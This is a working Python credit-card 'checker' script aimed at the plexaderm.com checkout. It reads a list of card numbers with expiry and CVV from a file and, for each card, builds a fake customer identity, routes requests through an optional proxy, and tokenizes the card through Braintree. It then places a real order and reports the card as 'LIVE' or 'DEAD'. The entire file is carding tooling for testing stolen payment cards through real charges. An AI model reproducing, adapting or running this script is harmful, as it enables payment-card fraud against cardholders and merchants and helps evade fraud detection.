import requests
import re
import json
import random
import string
import argparse
import urllib.parse
from urllib.parse import urljoin

class Colors:
    GREEN = "\033[92m"
    RED = "\033[91m"
    YELLOW = "\033[93m"
    CYAN = "\033[96m"
    MAGENTA = "\033[95m"
    RESET = "\033[0m"
    BOLD = "\033[1m"

class RandomData:
    FIRST_NAMES = ["James","John","Robert","Michael","William","David","Richard","Joseph","Thomas","Charles",
                   "Mary","Patricia","Jennifer","Linda","Elizabeth","Barbara","Susan","Jessica","Sarah","Karen",
                   "NHAT","MINH","TUAN","HOANG","LINH","THAO","HUY","DUNG","ANH","PHUONG"]
    LAST_NAMES = ["Smith","Johnson","Williams","Brown","Jones","Garcia","Miller","Davis","Rodriguez","Martinez",
                  "Nguyen","Tran","Le","Pham","Hoang","Huynh","Vu","Dang","Bui","Do"]
    CITIES = ["New York","Los Angeles","Chicago","Houston","Phoenix","Philadelphia","San Antonio","San Diego",
              "Dallas","San Jose","Austin","Jacksonville","Fort Worth","Columbus","Charlotte","San Francisco"]
    STREETS = ["Main St","Broadway","5th Ave","Wall St","Park Ave","Madison Ave","Lexington Ave","Market St",
               "Pine St","Oak St","Maple Ave","Elm St","Cedar Ln","Washington St","Jefferson Ave"]
    STATES = {"New York":"34","California":"5","Texas":"44","Florida":"9","Illinois":"13",
              "Pennsylvania":"38","Ohio":"36","Georgia":"10","North Carolina":"33","Michigan":"22"}

    @classmethod
    def generate(cls):
        fn = random.choice(cls.FIRST_NAMES)
        ln = random.choice(cls.LAST_NAMES)
        city = random.choice(list(cls.STATES.keys()))
        return {
            "firstName": fn, "lastName": ln,
            "email": fn.lower() + ln.lower() + str(random.randint(100,9999)) + "@gmail.com",
            "phone": str(random.randint(200,999)) + str(random.randint(100,999)) + str(random.randint(1000,9999)),
            "address1": str(random.randint(100,9999)) + " " + random.choice(cls.STREETS),
            "address2": city, "city": city,
            "stateId": cls.STATES[city], 
            "zip": "10080",
            "countryId": "1"
        }

class PlexadermChecker:
    def __init__(self, proxy=None):
        self.session = requests.Session()
        self.base_url = "https://plexaderm.com"
        self.proxy = {"http": proxy, "https": proxy} if proxy else None
        self.data = RandomData.generate()
        self.order_id = None
        self.visit_id = None
        self.bt_auth = None
        self.bt_token = None
        self.base_headers = {
            "accept-language": "vi,en-US;q=0.9,en;q=0.8",
            "dnt": "1",
            "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/149.0.0.0 Safari/537.36 Edg/149.0.0.0",
            "sec-ch-ua": '"Microsoft Edge";v="149", "Chromium";v="149", "Not)A;Brand";v="24"',
            "sec-ch-ua-mobile": "?0", "sec-ch-ua-platform": '"Windows"',
        }

    def _gen_uuid(self):
        return "".join(random.choices("abcdef0123456789", k=8)) + "-" +                "".join(random.choices("abcdef0123456789", k=4)) + "-" +                "".join(random.choices("abcdef0123456789", k=4)) + "-" +                "".join(random.choices("abcdef0123456789", k=4)) + "-" +                "".join(random.choices("abcdef0123456789", k=12))

    def _req(self, method, url, **kwargs):
        if self.proxy:
            kwargs["proxies"] = self.proxy
        return self.session.request(method, url, **kwargs)

    def _log_req(self, step, method, url, status, payload_preview, resp_preview):
        print(Colors.CYAN + f"[DEBUG {step}] {method} {url}" + Colors.RESET)
        print(Colors.YELLOW + f"  [STATUS] {status}" + Colors.RESET)
        if payload_preview:
            print(Colors.MAGENTA + f"  [PAYLOAD] {payload_preview[:500]}" + Colors.RESET)
        print(Colors.GREEN + f"  [RESPONSE] {resp_preview[:800]}" + Colors.RESET)

    def _extract_order_id(self, html_or_text):
        patterns = [
            r'"orderNumber":\s*"(\d+)"',
            r'"orderId":\s*"?(\d+)"?',
            r'data-order-id="(\d+)"',
            r'orderId=(\d+)',
            r'OrderId=(\d+)',
            r'"orderId":\"(\d+)\"',
            r'orderId\s*[=:]\s*(\d+)',
        ]
        for pat in patterns:
            m = re.search(pat, html_or_text)
            if m:
                return m.group(1)
        return None

    def _extract_bt_auth(self, resp_json):
        try:
            ct = resp_json.get("data", {}).get("ClientToken", "")
            if not ct:
                return None
            import base64
            dec = base64.b64decode(ct).decode("utf-8", errors="ignore")
            m = re.search(r'"authorizationFingerprint":"([^"]+)"', dec)
            return m.group(1) if m else None
        except:
            return None

    def _nav_step(self, path, step_name):
        """Navigate to checkout step to mature session, also extract orderId from HTML if present"""
        print(Colors.BOLD + f"[{step_name}] Navigate {path}" + Colors.RESET)
        url = self.base_url + path + "?m=" + self.visit_id
        if "step5" in path:
            url += "&un=4"
        elif "step7" in path:
            url += "&"
        resp = self._req("GET", url,
            headers={**self.base_headers, "accept": "text/html,*/*;q=0.8",
                     "sec-fetch-dest": "document", "sec-fetch-mode": "navigate",
                     "sec-fetch-site": "same-origin", "upgrade-insecure-requests": "1"})
        self._log_req(step_name, "GET", url, resp.status_code, "", resp.text[:600])

        # Try to extract orderId from HTML
        oid = self._extract_order_id(resp.text)
        if oid:
            self.order_id = oid
            print(Colors.GREEN + f"[OK] Extracted orderId from {step_name}: {oid}" + Colors.RESET)
        return resp

    def run_flow(self, card_number, exp_month, exp_year, cvv):
        # ===== STEP 0: INIT SESSION =====
        print("\n" + Colors.CYAN + "="*60 + Colors.RESET)
        print(Colors.BOLD + "[STEP 0] Init Session" + Colors.RESET)
        resp = self._req("GET", self.base_url, headers={**self.base_headers, "accept": "text/html,*/*;q=0.8",
            "sec-fetch-dest": "document", "sec-fetch-mode": "navigate", "sec-fetch-site": "none", "upgrade-insecure-requests": "1"})
        self.visit_id = self.session.cookies.get("mvisit", "")
        if not self.visit_id:
            self.visit_id = "".join(random.choices(string.digits, k=18))
        print(Colors.GREEN + "[OK]" + Colors.RESET + " visitId: " + self.visit_id)

        # ===== STEP 1: ADD TO CART =====
        print(Colors.BOLD + "[STEP 1] Add to Cart" + Colors.RESET)
        payload = {"items": [{"productId": 157831, "quantity": 1}], "withCartReset": False}
        resp = self._req("POST", self.base_url + "/api/cart/add",
            headers={**self.base_headers, "accept": "*/*", "content-type": "application/json",
                     "origin": self.base_url, "referer": self.base_url + "/products/rapid-reduction-serum",
                     "sec-fetch-dest": "empty", "sec-fetch-mode": "cors", "sec-fetch-site": "same-origin"},
            json=payload)
        self._log_req("STEP1", "POST", "/api/cart/add", resp.status_code, json.dumps(payload), resp.text)

        if resp.status_code == 200:
            try:
                j = resp.json()
                self.order_id = str(j.get("orderNumber", "")) or str(j.get("orderId", "")) or self._extract_order_id(resp.text)
            except:
                self.order_id = self._extract_order_id(resp.text)

        if not self.order_id:
            print(Colors.RED + "[ABORT] Khong extract duoc orderId tu add cart" + Colors.RESET)
            return False
        print(Colors.GREEN + "[OK]" + Colors.RESET + " orderId from add cart: " + self.order_id)

        # ===== STEP 1.5: NAVIGATE CHECKOUT STEPS (mature session + possibly get real orderId) =====
        self._nav_step("/checkout/plexaderm/step1", "STEP1.5")
        self._nav_step("/checkout/plexaderm/step5", "STEP1.6")
        self._nav_step("/checkout/plexaderm/step7", "STEP1.7")

        if not self.order_id:
            print(Colors.RED + "[ABORT] Khong co orderId sau khi navigate cac step" + Colors.RESET)
            return False
        print(Colors.GREEN + "[OK]" + Colors.RESET + " Final orderId: " + self.order_id)

        # ===== STEP 2: GET MERCHANT INFO + BT AUTH =====
        print(Colors.BOLD + "[STEP 2] Get Merchant Client Info" + Colors.RESET)
        resp = self._req("GET", self.base_url + "/data/GetMerchantClientInfo",
            headers={**self.base_headers, "accept": "*/*", "referer": self.base_url + "/checkout/plexaderm/step7?m=" + self.visit_id + "&",
                     "sec-fetch-dest": "empty", "sec-fetch-mode": "cors", "sec-fetch-site": "same-origin", "x-requested-with": "XMLHttpRequest"},
            params={"orderId": self.order_id})
        self._log_req("STEP2", "GET", "/data/GetMerchantClientInfo", resp.status_code, f"orderId={self.order_id}", resp.text)
        if resp.status_code == 200:
            try:
                j = resp.json()
                self.bt_auth = self._extract_bt_auth(j)
                if self.bt_auth:
                    print(Colors.GREEN + "[OK]" + Colors.RESET + " BT Auth: " + self.bt_auth[:50] + "...")
                else:
                    print(Colors.YELLOW + "[WARN] Khong extract duoc BT Auth, response: " + str(j)[:200] + Colors.RESET)
            except Exception as e:
                print(Colors.RED + "[ERROR] " + Colors.RESET + str(e))
        if not self.bt_auth:
            print(Colors.RED + "[ABORT] Khong co BT Auth" + Colors.RESET)
            return False

        # ===== STEP 3: SAVE CLIENT INFO (Round 1 - empty) =====
        print(Colors.BOLD + "[STEP 3] Save Client Info (empty)" + Colors.RESET)
        model = json.dumps({"ContainsCreditCard":"True","ContainsShippingData":"True","ContainsBillingData":"True",
            "ContainsPromoCode":"True","AutoDetectCreditCardType":"True","HasFinalCheckoutButton":"True",
            "ContainsGift":"False","ContainsAdditionalData":False,"ContainsGiftCard":"False",
            "ShippingCountryId":"1","ShippingFirstName":"","ShippingLastName":"","ShippingEmail":"",
            "ShippingPhone":"","ShippingAddress1":"","ShippingAddress2":"","ShippingZip":"","ShippingCity":"","ShippingStateId":None,
            "BillingSameAsShipping":True,"BillingCountryId":"1","BillingFirstName":"","BillingLastName":"","BillingEmail":"",
            "BillingPhone":"","BillingAddress1":"","BillingAddress2":"","BillingZip":"","BillingCity":"","BillingStateId":None}, separators=(',',':'))
        resp = self._req("POST", self.base_url + "/checkout/plexaderm/saveclientinfo",
            headers={**self.base_headers, "accept": "application/json, text/javascript, */*; q=0.01",
                     "content-type": "application/x-www-form-urlencoded; charset=UTF-8", "origin": self.base_url,
                     "referer": self.base_url + "/checkout/plexaderm/step7?m=" + self.visit_id + "&",
                     "sec-fetch-dest": "empty", "sec-fetch-mode": "cors", "sec-fetch-site": "same-origin", "x-requested-with": "XMLHttpRequest"},
            data={"model": model, "visitId": self.visit_id, "orderId": self.order_id})
        self._log_req("STEP3", "POST", "/checkout/plexaderm/saveclientinfo", resp.status_code, model[:200], resp.text)

        # ===== STEP 4: CALCULATE TAX =====
        print(Colors.BOLD + "[STEP 4] Calculate Tax And Surcharge" + Colors.RESET)
        tax_data = {
            "orderId": self.order_id,
            "address1": "", "address2": "", "city": "", "stateId": "", "zipCode": "",
            "productId": "10773", "contentVerisonId": "57088", "stringOffers": "[]", "code": "", "step": "7",
            "billingZip": "", "billingStateId": "", "shippingEmail": "", "billingEmail": "", "giftCard": ""
        }
        resp = self._req("POST", self.base_url + "/data/CalculateTaxAndSurcharge",
            headers={**self.base_headers, "accept": "*/*", "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
                     "origin": self.base_url, "referer": self.base_url + "/checkout/plexaderm/step7?m=" + self.visit_id + "&",
                     "sec-fetch-dest": "empty", "sec-fetch-mode": "cors", "sec-fetch-site": "same-origin", "x-requested-with": "XMLHttpRequest"},
            data=tax_data)
        self._log_req("STEP4", "POST", "/data/CalculateTaxAndSurcharge", resp.status_code, str(tax_data), resp.text)

        # ===== STEP 5: GET STATE/CITY BY ZIP =====
        print(Colors.BOLD + "[STEP 5] Get State And City By Zip" + Colors.RESET)
        resp = self._req("GET", self.base_url + "/Data/GetStateAndCityByZip",
            headers={**self.base_headers, "accept": "*/*", "referer": self.base_url + "/checkout/plexaderm/step7?m=" + self.visit_id + "&",
                     "sec-fetch-dest": "empty", "sec-fetch-mode": "cors", "sec-fetch-site": "same-origin", "x-requested-with": "XMLHttpRequest"},
            params={"zipCode": self.data["zip"], "countryId": self.data["countryId"], "versionId": "57088", "landingSlug": "", "ignoreIsStateActive": "false"})
        self._log_req("STEP5", "GET", "/Data/GetStateAndCityByZip", resp.status_code, f"zip={self.data['zip']}", resp.text)
        if resp.status_code == 200:
            try:
                j = resp.json()
                if isinstance(j, list) and len(j) >= 2:
                    self.data["city"] = j[0]
                    self.data["stateId"] = str(j[1])
                    print(Colors.GREEN + "[OK]" + Colors.RESET + " City=" + self.data["city"] + " StateId=" + self.data["stateId"])
            except:
                pass

        # ===== STEP 6: SAVE CLIENT INFO (Round 2 - full) =====
        print(Colors.BOLD + "[STEP 6] Save Client Info (full address)" + Colors.RESET)
        model = json.dumps({"ContainsCreditCard":"True","ContainsShippingData":"True","ContainsBillingData":"True",
            "ContainsPromoCode":"True","AutoDetectCreditCardType":"True","HasFinalCheckoutButton":"True",
            "ContainsGift":"False","ContainsAdditionalData":False,"ContainsGiftCard":"False",
            "ShippingCountryId":self.data["countryId"],"ShippingFirstName":self.data["firstName"],"ShippingLastName":self.data["lastName"],
            "ShippingEmail":self.data["email"],"ShippingPhone":self.data["phone"],"ShippingAddress1":self.data["address1"],
            "ShippingAddress2":self.data["address2"],"ShippingZip":self.data["zip"],"ShippingCity":self.data["city"],"ShippingStateId":self.data["stateId"],
            "BillingSameAsShipping":True,"BillingCountryId":self.data["countryId"],"BillingFirstName":self.data["firstName"],
            "BillingLastName":self.data["lastName"],"BillingEmail":self.data["email"],"BillingPhone":self.data["phone"],
            "BillingAddress1":self.data["address1"],"BillingAddress2":self.data["address2"],"BillingZip":self.data["zip"],
            "BillingCity":self.data["city"],"BillingStateId":self.data["stateId"]}, separators=(',',':'))
        resp = self._req("POST", self.base_url + "/checkout/plexaderm/saveclientinfo",
            headers={**self.base_headers, "accept": "application/json, text/javascript, */*; q=0.01",
                     "content-type": "application/x-www-form-urlencoded; charset=UTF-8", "origin": self.base_url,
                     "referer": self.base_url + "/checkout/plexaderm/step7?m=" + self.visit_id + "&",
                     "sec-fetch-dest": "empty", "sec-fetch-mode": "cors", "sec-fetch-site": "same-origin", "x-requested-with": "XMLHttpRequest"},
            data={"model": model, "visitId": self.visit_id, "orderId": self.order_id})
        self._log_req("STEP6", "POST", "/checkout/plexaderm/saveclientinfo", resp.status_code, model[:300], resp.text)

        # ===== STEP 7: BRAINTREE TOKENIZE =====
        print(Colors.BOLD + "[STEP 7] Braintree Tokenize" + Colors.RESET)
        bt_payload = {
            "clientSdkMetadata": {"source": "client", "integration": "dropin2", "sessionId": self._gen_uuid()},
            "query": "mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) { tokenizeCreditCard(input: $input) { token creditCard { bin brandCode last4 cardholderName expirationMonth expirationYear binData { prepaid healthcare debit durbinRegulated commercial payroll issuingBank countryOfIssuance productId } } } }",
            "variables": {"input": {"creditCard": {"number": card_number, "expirationMonth": exp_month, "expirationYear": exp_year, "cvv": cvv}, "options": {"validate": False}}},
            "operationName": "TokenizeCreditCard"
        }
        resp = self._req("POST", "https://payments.braintree-api.com/graphql",
            headers={**self.base_headers, "accept": "*/*", "authorization": "Bearer " + self.bt_auth,
                     "braintree-version": "2018-05-10", "content-type": "application/json",
                     "origin": "https://assets.braintreegateway.com", "referer": "https://assets.braintreegateway.com/",
                     "sec-fetch-dest": "empty", "sec-fetch-mode": "cors", "sec-fetch-site": "cross-site"},
            json=bt_payload)
        self._log_req("STEP7", "POST", "payments.braintree-api.com/graphql", resp.status_code, json.dumps(bt_payload)[:300], resp.text)
        if resp.status_code == 200:
            try:
                self.bt_token = resp.json()["data"]["tokenizeCreditCard"]["token"]
                print(Colors.GREEN + "[OK]" + Colors.RESET + " Token: " + self.bt_token)
            except Exception as e:
                print(Colors.RED + "[ERROR] Parse token failed: " + str(e) + Colors.RESET)
                return False
        else:
            print(Colors.RED + "[ERROR] " + Colors.RESET + resp.text[:200])
            return False

        # ===== STEP 8: PLACE ORDER =====
        print(Colors.BOLD + "[STEP 8] Place Order" + Colors.RESET)
        masked = card_number[:6] + "******" + card_number[-4:] if len(card_number) >= 10 else card_number
        cc_month = str(int(exp_month))
        cc_year = "20" + exp_year if len(exp_year) == 2 else exp_year

        data = {
            "PageOffers[0].OfferId": "149532", "PageOffers[0].OfferName": "free gift dev", "PageOffers[0].Quantity": "0",
            "CartOffers[0].OfferId": "157831", "CartOffers[0].OfferName": "PLXOOP166-Rapid Reduction Serum (6-Application Trial - $14.95/Single-Use Pods/One Time)_10/23", "CartOffers[0].Quantity": "1",
            "IsHidePayPalForMultiPay": "False", "PaymentMethod": "card", "ShowCheckoutConfirm": "False",
            "CheckoutConfirmTitle": "", "CheckoutConfirmText": "", "ContainsCreditCard": "True",
            "ContainsShippingData": "True", "ContainsBillingData": "True", "ContainsPromoCode": "True",
            "AutoDetectCreditCardType": "True", "HasFinalCheckoutButton": "True", "ContainsGift": "False",
            "ContainsAdditionalData": "False", "ContainsGiftCard": "False", "IsEmailConfirmationRequired": "False",
            "zipPrecalculation": self.data["zip"], "PromoCode": "",
            "ShippingCountryId": self.data["countryId"], "ShippingFirstName": self.data["firstName"], "ShippingLastName": self.data["lastName"],
            "ShippingEmail": self.data["email"], "ShippingPhone": self.data["phone"], "ShippingAddress1": self.data["address1"],
            "ShippingAddress2": self.data["address2"], "ShippingZip": self.data["zip"], "ShippingCity": self.data["city"], "ShippingStateId": self.data["stateId"],
            "MailingListAgreement": "false", "SmsListAgreement": "false",
            "CreditCardNumber": masked, "CreditCardMonth": cc_month, "CreditCardYear": cc_year, "CreditCardSecurityCode": cvv,
            "BillingSameAsShipping": "true", "BillingCountryId": self.data["countryId"], "BillingFirstName": self.data["firstName"],
            "BillingLastName": self.data["lastName"], "BillingEmail": self.data["email"], "BillingPhone": self.data["phone"],
            "BillingAddress1": self.data["address1"], "BillingAddress2": self.data["address2"], "BillingZip": self.data["zip"],
            "BillingCity": self.data["city"], "BillingStateId": self.data["stateId"],
            "IsContinuityOffersExists": "False", "ConfirmContinuity": "false",
            "CreditCardBin": card_number[:6], "Token": self.bt_token,
            "MerchantDeviceData": '{"device_session_id":"' + self._gen_uuid() + '"}',
        }
        resp = self._req("POST", self.base_url + "/checkout/plexaderm/step7?m=" + self.visit_id + "&",
            headers={**self.base_headers, "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
                     "content-type": "application/x-www-form-urlencoded", "origin": self.base_url,
                     "referer": self.base_url + "/checkout/plexaderm/step7?m=" + self.visit_id + "&",
                     "sec-fetch-dest": "document", "sec-fetch-mode": "navigate", "sec-fetch-site": "same-origin",
                     "sec-fetch-user": "?1", "upgrade-insecure-requests": "1"},
            data=data, allow_redirects=False)
        self._log_req("STEP8", "POST", "/checkout/plexaderm/step7", resp.status_code, str({k:v for k,v in list(data.items())[:5]}), resp.text[:500])
        print("[POST STATUS] " + str(resp.status_code))

        # ===== STEP 9: DETECT =====
        print(Colors.BOLD + "[STEP 9] Detect Result" + Colors.RESET)
        if resp.status_code == 302:
            loc = resp.headers.get("Location", "")
            full = loc if loc.startswith("http") else urljoin(self.base_url, loc)
            print(Colors.YELLOW + f"[REDIRECT] -> {full}" + Colors.RESET)
            resp2 = self._req("GET", full, headers={**self.base_headers, "accept": "text/html,*/*;q=0.8",
                "sec-fetch-dest": "document", "sec-fetch-mode": "navigate", "sec-fetch-site": "same-origin", "upgrade-insecure-requests": "1"})
            html = resp2.text
            self._log_req("STEP9-GET", "GET", full, resp2.status_code, "", html[:1000])

            m = re.search(r'<input[^>]*id="OrderValidationResult"[^>]*value="([^"]+)"', html)
            if m:
                result = m.group(1)
                print("[OrderValidationResult] = " + result)
                if result == "MerchantDecline":
                    print(Colors.RED + Colors.BOLD + ">>> DECLINED <<<" + Colors.RESET)
                    return False
                elif result == "Success":
                    print(Colors.GREEN + Colors.BOLD + ">>> CHARGED / LIVE <<<" + Colors.RESET)
                    return True
                elif result == "ZipMismatch":
                    print(Colors.YELLOW + ">>> ZIP MISMATCH (retry voi zip khac) <<<" + Colors.RESET)
                    return None
                else:
                    print(Colors.YELLOW + ">>> UNKNOWN: " + result + " <<<" + Colors.RESET)
                    return None
            if "AlertTransactionDeclined" in html or "We\'re sorry, but your transaction was declined" in html:
                print(Colors.RED + Colors.BOLD + ">>> DECLINED (Dialog) <<<" + Colors.RESET)
                return False
            if "Thank you" in html or "OrderConfirmation" in html:
                print(Colors.GREEN + Colors.BOLD + ">>> CHARGED / LIVE (Thank you) <<<" + Colors.RESET)
                return True
            print(Colors.YELLOW + "[WARN] Khong xac dinh duoc status" + Colors.RESET)
            with open("debug_" + card_number[-4:] + ".html", "w", encoding="utf-8") as f:
                f.write(html)
            return None
        else:
            print(Colors.RED + "[ERROR] Status " + str(resp.status_code) + ": " + resp.text[:500] + Colors.RESET)
            with open("debug_" + card_number[-4:] + ".html", "w", encoding="utf-8") as f:
                f.write(resp.text)
            return False


def parse_card(line):
    p = line.strip().split("|")
    return (p[0], p[1], p[2], p[3]) if len(p) >= 4 else (None, None, None, None)


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("-f", "--file", default="cc.txt")
    parser.add_argument("-p", "--proxy", default=None)
    args = parser.parse_args()

    try:
        with open(args.file, "r", encoding="utf-8") as f:
            lines = [l.strip() for l in f if l.strip() and not l.startswith("#")]
    except FileNotFoundError:
        print(Colors.RED + "[ERROR] Khong tim thay " + args.file + Colors.RESET)
        return

    print(Colors.CYAN + Colors.BOLD + "\n" + "="*60 + Colors.RESET)
    print(Colors.CYAN + Colors.BOLD + "  PLEXADERM CHECKER (FIXED v3) - Cards: " + str(len(lines)) + Colors.RESET)
    print(Colors.CYAN + Colors.BOLD + "="*60 + Colors.RESET)

    live = dead = err = 0
    for i, line in enumerate(lines, 1):
        cc, mm, yy, cvv = parse_card(line)
        if not cc:
            print(Colors.YELLOW + "[SKIP] Format loi: " + line + Colors.RESET)
            continue
        print("\n" + Colors.MAGENTA + "─"*60 + Colors.RESET)
        print(Colors.BOLD + "[" + str(i) + "/" + str(len(lines)) + "] " + cc[:6] + "******" + cc[-4:] + " | " + mm + "/" + yy + Colors.RESET)
        print(Colors.MAGENTA + "─"*60 + Colors.RESET)
        try:
            r = PlexadermChecker(proxy=args.proxy).run_flow(cc, mm, yy, cvv)
            if r is True: live += 1
            elif r is False: dead += 1
            else: err += 1
        except Exception as e:
            print(Colors.RED + "[ERROR] " + str(e) + Colors.RESET)
            err += 1
        print(Colors.CYAN + "Live=" + str(live) + " | Dead=" + str(dead) + " | Error=" + str(err) + " | Remain=" + str(len(lines)-i) + Colors.RESET)

    print("\n" + Colors.CYAN + Colors.BOLD + "="*60 + Colors.RESET)
    print(Colors.CYAN + Colors.BOLD + "  DONE: LIVE=" + str(live) + " | DEAD=" + str(dead) + " | ERROR=" + str(err) + Colors.RESET)
    print(Colors.CYAN + Colors.BOLD + "="*60 + Colors.RESET)


if __name__ == "__main__":
    main()